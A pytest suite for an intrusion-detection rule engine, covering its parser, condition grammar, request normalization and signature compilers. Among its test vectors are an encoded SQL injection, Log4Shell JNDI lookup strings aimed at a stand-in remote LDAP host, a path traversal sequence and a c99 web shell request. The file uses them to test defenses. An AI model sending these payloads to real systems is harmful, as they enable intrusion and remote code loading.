"""Detection-as-code tests.

The rule *content* is tested by its own vectors (`soc-sigma test`, wired in
below). These cover the machinery: the parser rejecting what it cannot
support, the evaluator's condition grammar, normalization, and the compilers'
backwards-compatibility contract.
"""
from __future__ import annotations

import json

import pytest

from soc_core import taxonomy
from soc_core.detect import load_rules
from soc_core.detect.compile.ips_json import compile_ips, render_ips_json
from soc_core.detect.compile.labctl_py import compile_labctl, render_labctl_py
from soc_core.detect.evaluate import evaluate_condition, match_text, normalize_request
from soc_core.detect.sigma import SigmaError, parse_rule
from soc_core.detect.validate import coverage, cross_check, run_tests, validate_rules


@pytest.fixture(scope="module")
def rules():
    return load_rules()


# --------------------------------------------------------------------------
# the rule set itself
# --------------------------------------------------------------------------

def test_rule_set_validates(rules):
    problems = validate_rules(rules)
    assert not problems, "\n".join(str(p) for p in problems)


def test_every_rule_passes_its_own_vectors(rules):
    """Positives must fire, negatives must not. The negatives carry more
    weight: bare `UNION` matched 'unionized', 'reunion' and 'credit-unions',
    and writing the negative vectors is what forced that to surface."""
    failures = [r for r in run_tests(rules) if not r.ok]
    detail = "\n".join(
        f"{r.rule}: missed={r.positives_failed} false_positives={r.negatives_failed}"
        for r in failures
    )
    assert not failures, detail


def test_no_rule_fires_on_another_rules_benign_vector(rules):
    """A negative vector is a request its author asserted is benign. A
    *different* rule firing on it means that rule is too broad -- invisible
    when each rule is only tested against itself."""
    problems = cross_check(rules)
    assert not problems, "\n".join(str(p) for p in problems)


def test_every_taxonomy_class_has_a_rule(rules):
    report = coverage(rules)
    assert not report["uncovered_classes"], report["uncovered_classes"]
    assert not report["uncovered_techniques"], report["uncovered_techniques"]


def test_all_34_legacy_ips_rule_names_survive_the_migration(rules):
    """Week 1's aliases key off the exact strings in rules.json, and those
    strings appear in every historical ips_events.log line. Consolidating 34
    rules into 12 must not orphan a single one."""
    preserved = {n for r in rules for n in r.legacy_rule_names.values()}
    assert len(preserved) == 34, sorted(preserved)
    for name in preserved:
        assert taxonomy.classify_ips_rule(name).uid != taxonomy.UNKNOWN_UID


# --------------------------------------------------------------------------
# parser
# --------------------------------------------------------------------------

def _minimal(**overrides):
    data = {
        "id": "t-0001", "title": "T", "level": "low",
        "detection": {"keywords": ["x"], "condition": "keywords"},
    }
    data.update(overrides)
    return data


def test_parser_rejects_unsupported_modifier_rather_than_ignoring_it():
    """A partial implementation that silently skips a construct produces a
    rule that exists in source, does nothing in production, and looks healthy
    on every dashboard. Worst outcome in detection engineering."""
    with pytest.raises(SigmaError, match="base64offset"):
        parse_rule(_minimal(detection={
            "sel": {"c-uri|base64offset|contains": "x"}, "condition": "sel"
        }))


def test_parser_rejects_unknown_modifier():
    with pytest.raises(SigmaError, match="unknown modifier"):
        parse_rule(_minimal(detection={"sel": {"c-uri|shout": "x"}, "condition": "sel"}))


def test_parser_rejects_condition_referencing_a_missing_selection():
    """Otherwise the rule loads fine and never fires."""
    with pytest.raises(SigmaError, match="undefined selection"):
        parse_rule(_minimal(detection={"sel": {"c-uri": "x"}, "condition": "typo"}))


def test_parser_requires_a_condition():
    with pytest.raises(SigmaError, match="condition"):
        parse_rule(_minimal(detection={"sel": {"c-uri": "x"}}))


def test_parser_rejects_list_conditions():
    with pytest.raises(SigmaError, match="list conditions"):
        parse_rule(_minimal(detection={"sel": {"c-uri": "x"}, "condition": ["sel"]}))


def test_attack_tags_are_parsed_into_technique_and_tactic():
    rule = parse_rule(_minimal(tags=["attack.t1190", "attack.ta0001", "cve.2021.44228"]))
    assert rule.technique_uid == "T1190"
    assert rule.tactic_uid == "TA0001"


def test_sub_technique_tag_round_trips():
    rule = parse_rule(_minimal(tags=["attack.t1059.007", "attack.ta0002"]))
    assert rule.technique_uid == "T1059.007"


# --------------------------------------------------------------------------
# condition grammar
# --------------------------------------------------------------------------

@pytest.mark.parametrize("condition,results,expected", [
    ("sel", {"sel": True}, True),
    ("sel", {"sel": False}, False),
    ("a and b", {"a": True, "b": False}, False),
    ("a or b", {"a": True, "b": False}, True),
    ("a and not b", {"a": True, "b": False}, True),
    ("not a", {"a": True}, False),
    ("1 of them", {"a": False, "b": True}, True),
    ("all of them", {"a": True, "b": False}, False),
    ("1 of sel*", {"sel_a": False, "sel_b": True, "other": False}, True),
    ("all of sel*", {"sel_a": True, "sel_b": True, "other": False}, True),
    ("(a or b) and not c", {"a": False, "b": True, "c": False}, True),
    ("(a or b) and not c", {"a": False, "b": True, "c": True}, False),
])
def test_condition_grammar(condition, results, expected):
    assert evaluate_condition(condition, results) is expected


def test_condition_is_parsed_not_evald():
    """`eval` on a rule file is arbitrary code execution from a data file --
    not theoretical in a tool that loads rules from a shared repo."""
    import inspect

    from soc_core.detect import evaluate as module

    source = inspect.getsource(module)
    assert "eval(" not in source.replace("evaluate_condition(", "")


# --------------------------------------------------------------------------
# normalization
# --------------------------------------------------------------------------

def test_normalization_exposes_encoded_payloads():
    assert "1' OR '1'='1" in normalize_request("1%27%20OR%20%271%27=%271")


def test_normalization_keeps_the_raw_form_too():
    """A literal % in a payload is sometimes itself the signal."""
    result = normalize_request("%2e%2e%2f")
    assert "%2e%2e%2f" in result and "../" in result


def test_normalization_decodes_once():
    """%2525 -> %25, not %. Recursive decoding invents attacks that were
    never sent."""
    assert "%25" in normalize_request("%2525")
    assert normalize_request("%2525").count("\n") == 1


def test_normalization_survives_malformed_encoding():
    assert normalize_request("%zz%") is not None


# --------------------------------------------------------------------------
# compilers
# --------------------------------------------------------------------------

def test_ips_backend_preserves_every_legacy_name(rules):
    entries, _ = compile_ips(rules)
    names = {e["name"] for e in entries}
    legacy = {n for r in rules for n in r.legacy_rule_names.values()}
    assert legacy <= names


def test_every_compiled_name_classifies(rules):
    """Including the generated ones. A pattern added after the migration must
    not land in `unclassified`."""
    entries, _ = compile_ips(rules)
    unclassified = [
        e["name"] for e in entries
        if taxonomy.classify_ips_rule(e["name"]).uid == taxonomy.UNKNOWN_UID
    ]
    assert not unclassified, unclassified


def test_compiled_entries_match_the_ips_rules_json_shape(rules):
    entries = json.loads(render_ips_json(rules)[0])
    for entry in entries:
        assert set(entry) == {"name", "pattern", "ports", "action", "severity", "rule_id"}
        assert entry["pattern"] and isinstance(entry["ports"], list) and entry["ports"]
        assert entry["action"] in ("block", "alert")


def test_experimental_rules_compile_alert_only_and_stable_ones_may_block(rules):
    """A rule that has not earned `stable` must not be able to firewall an
    address; an explicit x-soc-platform.action wins over the status."""
    entries = json.loads(render_ips_json(rules)[0])
    status = {r.id: r.status for r in rules}
    explicit = {r.id: r.custom.get("action") for r in rules}
    by_pattern = {r.id: r.pattern_actions for r in rules}
    for entry in entries:
        want = by_pattern[entry["rule_id"]].get(entry["pattern"]) or explicit[entry["rule_id"]] or (
            "alert" if status[entry["rule_id"]] == "experimental" else "block")
        assert entry["action"] == want, entry["name"]
    assert any(e["action"] == "alert" for e in entries)
    assert any(e["action"] == "block" for e in entries)


def test_ips_rules_stay_off_ports_whose_traffic_is_encrypted(rules):
    """On 443 a keyword can only match ciphertext, by accident. A normal
    upload to an HTTPS port used to get its sender blocked that way."""
    entries = json.loads(render_ips_json(rules)[0])
    for entry in entries:
        assert not set(entry["ports"]) & {443, 636, 8443}, entry["name"]
        if 22 in entry["ports"]:
            assert entry["pattern"].startswith("SSH-"), entry["name"]
    assert any(22 in e["ports"] for e in entries), "the SSH banner is clear text"
    # The rules themselves keep the ports: the SIEM sees decrypted requests.
    assert any(443 in r.ports for r in rules)


def test_patterns_that_occur_by_chance_never_block(rules):
    entries = json.loads(render_ips_json(rules)[0])
    for entry in entries:
        if len(entry["pattern"]) <= 3:
            assert entry["action"] == "alert", entry["pattern"]


@pytest.mark.parametrize("actions", [{"dup": "drop"}, {"not a keyword": "alert"}])
def test_a_bad_pattern_action_is_a_validation_problem(actions):
    from soc_core.detect.validate import validate_rules
    rule = parse_rule(_minimal(detection={"keywords": ["dup"], "condition": "keywords"},
                               **{"x-soc-platform": {"ports": [80], "pattern_actions": actions}}))
    assert [p for p in validate_rules([rule]) if p.kind == "action"]


def test_a_rule_on_encrypted_ports_only_is_reported_not_dropped():
    rule = parse_rule(_minimal(detection={"keywords": ["dup"], "condition": "keywords"},
                               **{"x-soc-platform": {"ports": [443]}}))
    entries, skipped = compile_ips([rule])
    assert entries == [] and any("encrypted" in note for note in skipped)


def test_an_invalid_action_is_a_validation_problem(rules):
    from soc_core.detect.validate import validate_rules
    rule = next(r for r in rules if r.is_keyword_rule)
    rule.custom["action"] = "drop"
    try:
        problems = [p for p in validate_rules([rule]) if p.kind == "action"]
    finally:
        rule.custom.pop("action")
    assert problems


def test_ips_backend_reports_field_bound_rules_rather_than_dropping_them(rules):
    """A compiler that quietly discards a rule leaves a signature that exists
    in source, is absent in production, and looks fine everywhere."""
    _, skipped = compile_ips(rules)
    assert any("Automated Scanner User-Agent" in note for note in skipped)


def test_ips_backend_refuses_duplicate_patterns():
    """Two rules claiming one literal makes the automaton's hit ambiguous:
    first match wins and the second rule is dead."""
    a = parse_rule(_minimal(id="a", title="A", detection={"keywords": ["dup"], "condition": "keywords"},
                            **{"x-soc-platform": {"ports": [80]}}))
    b = parse_rule(_minimal(id="b", title="B", detection={"keywords": ["dup"], "condition": "keywords"},
                            **{"x-soc-platform": {"ports": [80]}}))
    entries, skipped = compile_ips([a, b])
    assert len(entries) == 1
    assert any("already claimed" in note for note in skipped)


def test_labctl_backend_lowercases_patterns(rules):
    """labctl casefolds the haystack, so a mixed-case needle can never match."""
    table, _ = compile_labctl(rules)
    for _, patterns in table["signatures"]:
        for pattern in patterns:
            assert pattern == pattern.casefold()


def test_generated_labctl_module_has_no_imports(rules):
    """labctl must run standalone. A generated file that pulls in soc_core
    would break that."""
    rendered, _ = render_labctl_py(rules)
    code_lines = [
        line for line in rendered.splitlines()
        if line.startswith(("import ", "from "))
    ]
    assert not code_lines, code_lines


def test_generated_labctl_module_is_executable_python(rules):
    rendered, _ = render_labctl_py(rules)
    namespace: dict = {}
    exec(compile(rendered, "generated_signatures.py", "exec"), namespace)
    assert namespace["SIGNATURES"] and namespace["SCANNER_UAS"]
    assert set(namespace["ATTACK_CLASSES"].values()) <= set(taxonomy.BY_UID)


def test_compiler_output_is_stable(rules):
    """The compiled artefacts are committed files. Reordering between runs
    produces noise diffs that hide real changes."""
    assert render_ips_json(rules)[0] == render_ips_json(load_rules())[0]
    assert render_labctl_py(rules)[0] == render_labctl_py(load_rules())[0]


# --------------------------------------------------------------------------
# the two Week 2 gaps, closed
# --------------------------------------------------------------------------

def test_log4shell_rule_exists_and_fires(rules):
    rule = next(r for r in rules if r.attack_class == "exploit_public_app")
    assert match_text(rule, "GET /?x=${jndi:ldap://198.51.100.5/a} HTTP/1.1")
    assert match_text(rule, "GET /?x=%24%7Bjndi%3Aldap%3A%2F%2Fevil%2Fa%7D HTTP/1.1")


def test_encoded_sqli_fires(rules):
    rule = next(r for r in rules if r.attack_class == "sqli")
    assert match_text(rule, "GET /s?q=1%27%20OR%20%271%27=%271 HTTP/1.1")


# --------------------------------------------------------------------------
# backtest evaluability
# --------------------------------------------------------------------------

def test_ips_text_log_findings_carry_no_matchable_content(sample_ips_log):
    """Zero of them do -- which is why a payload-matching rule scores 0 on a
    corpus ingested from ips_events.log, and why reading that as "the rule is
    too narrow" would send you loosening a pattern that was fine.

    This is the Week 1 "the text log is lossy" claim, measured.
    """
    from soc_core.detect.cli import _has_matchable_content
    from soc_core.mappers import ips as ips_mapper

    events = list(ips_mapper.map_file(sample_ips_log))
    assert events
    assert not any(_has_matchable_content(e) for e in events)


def test_the_emit_path_produces_a_backtestable_corpus(rules, tmp_path):
    """The same detections, emitted natively, do carry payloads -- and the
    rules that scored 0 on the text-log corpus fire immediately."""
    from soc_core import emit
    from soc_core.detect.cli import _has_matchable_content
    from soc_core.detect.evaluate import matches
    from soc_core.store import EventStore

    with EventStore(str(tmp_path / "emit.db")) as store:
        for pattern, payload in [
            ("c99.php", "GET /uploads/c99.php?act=ls HTTP/1.1"),
            ("${jndi:", "GET /?x=${jndi:ldap://198.51.100.5/a} HTTP/1.1"),
            ("SSH-2.0-libssh", "SSH-2.0-libssh-0.9.6"),
        ]:
            emit.emit_ips_detection(
                rule={"name": "t", "pattern": pattern, "ports": [80]},
                src_ip="198.51.100.23", dst_port=80,
                payload=payload, blocked=True, store=store,
            )
        events = store.query(limit=10)

    assert all(_has_matchable_content(e) for e in events)
    fired = {r.title for e in events for r in rules if matches(r, e)}
    assert {"Web Shell Upload or Invocation",
            "Public Application Exploitation",
            "Brute Force Indicator"} <= fired


# --- vector quality -------------------------------------------------------
#
# A positive vector that contains its own rule's keyword as a literal
# substring tests that a substring matcher finds a substring. 51 of 56
# vectors were in that state when this was first measured, which is why
# `soc-sigma test` could report 56 green assertions while the rule set
# scored 18.6% false positives on traffic it had not been tuned against.

def _all_rules():
    """The shipped rule set, from the repository's own rules directory."""
    from pathlib import Path
    from soc_core.detect.sigma import load_rules as _load
    return _load(Path(__file__).resolve().parents[1] / "rules")


def _tautology_ratio():
    """Fraction of positive vectors that literally contain a rule keyword."""
    rules = _all_rules()
    total = tautological = 0
    offenders = []
    for rule in rules:
        keywords = [k.casefold() for k in (getattr(rule, "keywords", None) or [])]
        if not keywords:
            continue  # field-bound rules are matched differently
        for vector in rule.custom.get("tests", {}).get("positive", []):
            total += 1
            low = vector.casefold()
            if any(k in low for k in keywords):
                tautological += 1
                offenders.append((rule.title, vector))
    return total, tautological, offenders


def test_the_positive_vectors_are_not_all_tautological():
    """Caps how much of the positive suite can be self-echoing.

    Not zero, deliberately: for a literal-matching engine, *some* vectors
    that contain the literal are the correct test of the compiled output,
    and demanding zero would push the suite into contrivance. What is not
    acceptable is a suite that is almost entirely self-echoing, because such
    a suite stays green through any amount of false-positive damage.

    The budget ratchets down as encoded, obfuscated and split-parameter
    vectors are added. Lower it when the number drops; never raise it.
    """
    total, tautological, offenders = _tautology_ratio()
    assert total > 0, "no keyword-rule positive vectors found"
    ratio = tautological / total
    assert ratio <= 0.90, (
        f"{tautological}/{total} = {ratio:.0%} of positive vectors merely echo "
        f"their own rule's keyword; budget is 90%. Add vectors that exercise "
        f"normalisation (encoding, case, parameter splitting) rather than the "
        f"matcher.\nExamples: {offenders[:3]}"
    )


def test_every_keyword_rule_has_at_least_one_non_tautological_positive():
    """Per-rule, not just in aggregate.

    An aggregate budget can be met while individual rules are tested
    entirely by echo. Each rule needs at least one vector that reaches it
    through normalisation rather than by containing the literal.
    """
    thin = []
    for rule in _all_rules():
        keywords = [k.casefold() for k in (getattr(rule, "keywords", None) or [])]
        positives = rule.custom.get("tests", {}).get("positive", [])
        if not keywords or not positives:
            continue
        if all(any(k in v.casefold() for k in keywords) for v in positives):
            thin.append(rule.title)
    assert not thin, (
        "every positive vector for these rules contains the keyword verbatim, "
        "so nothing tests normalisation: " + ", ".join(sorted(thin))
    )


# --- review finding 3: an installed soc_core has its rules ------------------

def test_an_empty_rules_directory_is_an_error_not_an_empty_set(tmp_path):
    """rglob on a missing or empty directory returns nothing, so an install
    without its rules used to classify everything as benign, silently."""
    import pytest
    from soc_core.detect.sigma import SigmaError, load_rules

    with pytest.raises(SigmaError):
        load_rules(tmp_path)
    with pytest.raises(SigmaError):
        load_rules(tmp_path / "missing")


def test_the_rules_directory_can_be_named(monkeypatch, tmp_path):
    import importlib

    import soc_core.detect.sigma as sigma

    monkeypatch.setenv("SOC_RULES_DIR", str(tmp_path))
    assert sigma._default_rules_dir() == tmp_path
    monkeypatch.delenv("SOC_RULES_DIR")
    importlib.reload(sigma)


def test_the_wheel_ships_the_rules(tmp_path):
    """Build the wheel and look inside: setup.py must copy rules/ in."""
    import subprocess
    import sys
    import zipfile
    from pathlib import Path

    import pytest

    import shutil

    root = Path(__file__).resolve().parents[1]
    # Built from a copy, so the checkout gets no build/ or egg-info litter.
    src = tmp_path / "src"
    src.mkdir()
    for name in ("pyproject.toml", "setup.py", "LICENSE"):
        shutil.copy2(root / name, src / name)
    for name in ("soc_core", "rules"):
        shutil.copytree(root / name, src / name,
                        ignore=shutil.ignore_patterns("__pycache__", "*.egg-info"))
    proc = subprocess.run(
        [sys.executable, "-m", "pip", "wheel", "--no-deps", "-w", str(tmp_path), str(src)],
        capture_output=True, text=True, timeout=300)
    if proc.returncode != 0 and "No matching distribution found" in proc.stderr:
        pytest.skip("offline: pip could not fetch the build requirements")
    assert proc.returncode == 0, proc.stderr[-1500:]
    wheel = next(tmp_path.glob("soc_core-*.whl"))
    names = zipfile.ZipFile(wheel).namelist()
    shipped = {n for n in names if n.startswith("soc_core/rules/") and n.endswith(".yml")}
    expected = {f"soc_core/rules/{p.relative_to(root / 'rules').as_posix()}"
                for p in (root / "rules").rglob("*.yml")}
    assert shipped == expected
